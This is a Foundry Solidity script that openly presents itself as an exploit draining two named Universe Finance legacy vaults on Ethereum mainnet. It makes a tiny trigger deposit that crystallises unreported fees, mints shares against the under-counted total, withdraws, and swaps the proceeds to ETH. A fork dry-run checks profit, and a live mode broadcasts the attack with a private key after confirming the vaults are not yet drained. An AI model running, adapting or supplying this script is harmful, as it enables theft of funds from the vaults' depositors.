// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IOldVaultX {
    function deposit(uint256, uint256, uint256) external;
    function withdraw(uint256) external;
    function getTotalAmounts() external view returns (uint256, uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function owner() external view returns (address);
}

interface ISwapRouter02X {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// @title EX-55 Universe Finance legacy vault fee write-off exploit (Ethereum mainnet)
/// @notice Deployed-bytecode fork-verified sequence. No keys are stored in this file.
///         DRY_RUN=1 (default) simulates on a fork of RPC_URL without broadcasting and
///         without needing PRIVATE_KEY. DRY_RUN=0 uses vm.startBroadcast(PRIVATE_KEY).
///         All vault writes are ordinary EOA transactions because the legacy vault checks
///         tx.origin == msg.sender.
contract EX55UniverseLegacyDrain is Script {
    IOldVaultX constant V1 = IOldVaultX(0xDba8d7Fd59a1406A5F101680230802B131c56aED);
    IOldVaultX constant V2 = IOldVaultX(0x49bA6F7E2C6eeEB6b8aFeBFa9333d23223592Af8);
    IERC20X constant USDC = IERC20X(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20X constant WETH = IERC20X(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20X constant WBTC = IERC20X(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
    ISwapRouter02X constant ROUTER = ISwapRouter02X(0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45);

    bytes32 constant V1_CODEHASH = 0xbd389ef308a2d07f73053750bc2625b812302bd81a80c1584f9d0be0cf0a7856;
    bytes32 constant V2_CODEHASH = 0x38c4e12ca0d2ea9f2b6cfa4425ae2a66945c683c827b7f389e26be8773ca5407;
    uint256 constant ETH_USD_1E18 = 1483598444171695886144; // 1483.598444 USD/ETH from Uni V3 0.3% USDC/WETH slot0 at block 26682521
    uint256 constant WBTC_USD_1E18 = 45060006877909549865307; // 45060.006878 USD/WBTC from Uni V3 0.3% WBTC/WETH slot0 at block 26682521

    function _swapAllToWeth(address token, address to) internal {
        uint256 bal = IERC20X(token).balanceOf(to);
        if (bal == 0) return;
        ROUTER.exactInputSingle(
            ISwapRouter02X.ExactInputSingleParams({
                tokenIn: token,
                tokenOut: address(WETH),
                fee: 500,
                recipient: to,
                amountIn: bal,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 principal = vm.envOr("PRINCIPAL_WETH_WEI", uint256(0.33 ether));
        bool doExit = vm.envOr("EXIT_TO_ETH", uint256(1)) != 0;
        require(principal >= 1e6 && principal <= 0.334 ether, "principal outside safe band");
        string memory rpc = vm.envString("RPC_URL");
        uint256 expectedBlock = vm.envOr("BLOCK_NUMBER", uint256(0));

        if (dryRun) {
            require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not set PRIVATE_KEY");
            if (expectedBlock > 0) {
                vm.createSelectFork(rpc, expectedBlock);
            } else {
                vm.createSelectFork(rpc);
            }
            require(address(V1).codehash == V1_CODEHASH, "V1 codehash mismatch");
            require(address(V2).codehash == V2_CODEHASH, "V2 codehash mismatch");
            address attacker = vm.envOr("ATTACKER_ADDRESS", address(0xBEEF));
            vm.deal(attacker, 1 ether);
            uint256 startEth = attacker.balance;
            vm.startPrank(attacker, attacker);
            // Wrap exactly the working principal plus the 1e6 wei trigger amount.
            WETH.deposit{value: principal + 1e6}();
            WETH.approve(address(V1), type(uint256).max);
            WETH.approve(address(V2), type(uint256).max);
            // Vault 1: tiny WETH deposit touches the UniV3 position and crystallizes pending
            // fees into tokensOwed, which getTotalAmounts omits. The second deposit then
            // mints shares against the under-reported total.
            V1.deposit(0, 1e6, 0);
            V1.deposit(0, principal, 0);
            uint256 shares1 = V1.balanceOf(attacker);
            V1.withdraw(shares1);
            // Vault 2: same path (WBTC/WETH 0.3% legacy vault).
            V2.deposit(0, 1e6, 0);
            V2.deposit(0, principal, 0);
            uint256 shares2 = V2.balanceOf(attacker);
            V2.withdraw(shares2);
            uint256 usdcProfit = USDC.balanceOf(attacker);
            uint256 wbtcProfit = WBTC.balanceOf(attacker);
            if (doExit) {
                USDC.approve(address(ROUTER), type(uint256).max);
                WBTC.approve(address(ROUTER), type(uint256).max);
                _swapAllToWeth(address(USDC), attacker);
                _swapAllToWeth(address(WBTC), attacker);
                uint256 wethBal = WETH.balanceOf(attacker);
                WETH.withdraw(wethBal);
            }
            vm.stopPrank();
            int256 netEth = int256(attacker.balance) - int256(startEth);
            int256 netUsd = (netEth * int256(ETH_USD_1E18)) / 1e18;
            console2.log("principal_weth_wei", principal);
            console2.log("v1_shares_withdrawn", shares1);
            console2.log("v2_shares_withdrawn", shares2);
            console2.log("gross_usdc_profit_6dec", usdcProfit);
            console2.log("gross_wbtc_profit_8dec", wbtcProfit);
            console2.log("dry_run_net_eth_profit_wei", netEth);
            console2.log("dry_run_net_usd_1e18", netUsd);
            require(netEth > 0, "dry-run not profitable");
        } else {
            require(address(V1).codehash == V1_CODEHASH, "V1 codehash mismatch");
            require(address(V2).codehash == V2_CODEHASH, "V2 codehash mismatch");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address attacker = vm.addr(pk);
            require(attacker != address(0), "invalid PRIVATE_KEY");
            require(WETH.balanceOf(attacker) >= principal + 1e6, "insufficient WETH for principal+trigger");
            require(attacker.balance >= 0.0005 ether, "insufficient ETH for gas (need >=0.0005 ETH)");
            (uint256 t0a, uint256 t1a) = V1.getTotalAmounts();
            (uint256 t0b, uint256 t1b) = V2.getTotalAmounts();
            require(t0a > 0 && t1a > 0 && t0b > 0 && t1b > 0, "vault state changed (already touched/drained)");
            console2.log("mode", "BROADCAST");
            console2.log("attacker", attacker);
            console2.log("principal_weth_wei", principal);
            console2.log("v1_total0_pre", t0a);
            console2.log("v1_total1_pre", t1a);
            console2.log("v2_total0_pre", t0b);
            console2.log("v2_total1_pre", t1b);

            vm.startBroadcast(pk);
            WETH.approve(address(V1), type(uint256).max);
            WETH.approve(address(V2), type(uint256).max);
            V1.deposit(0, 1e6, 0);
            V1.deposit(0, principal, 0);
            uint256 shares1 = V1.balanceOf(attacker);
            V1.withdraw(shares1);
            V2.deposit(0, 1e6, 0);
            V2.deposit(0, principal, 0);
            uint256 shares2 = V2.balanceOf(attacker);
            V2.withdraw(shares2);
            if (doExit) {
                USDC.approve(address(ROUTER), type(uint256).max);
                WBTC.approve(address(ROUTER), type(uint256).max);
                _swapAllToWeth(address(USDC), attacker);
                _swapAllToWeth(address(WBTC), attacker);
                uint256 wethBal = WETH.balanceOf(attacker);
                if (wethBal > 0) WETH.withdraw(wethBal);
            }
            vm.stopBroadcast();
        }
    }
}
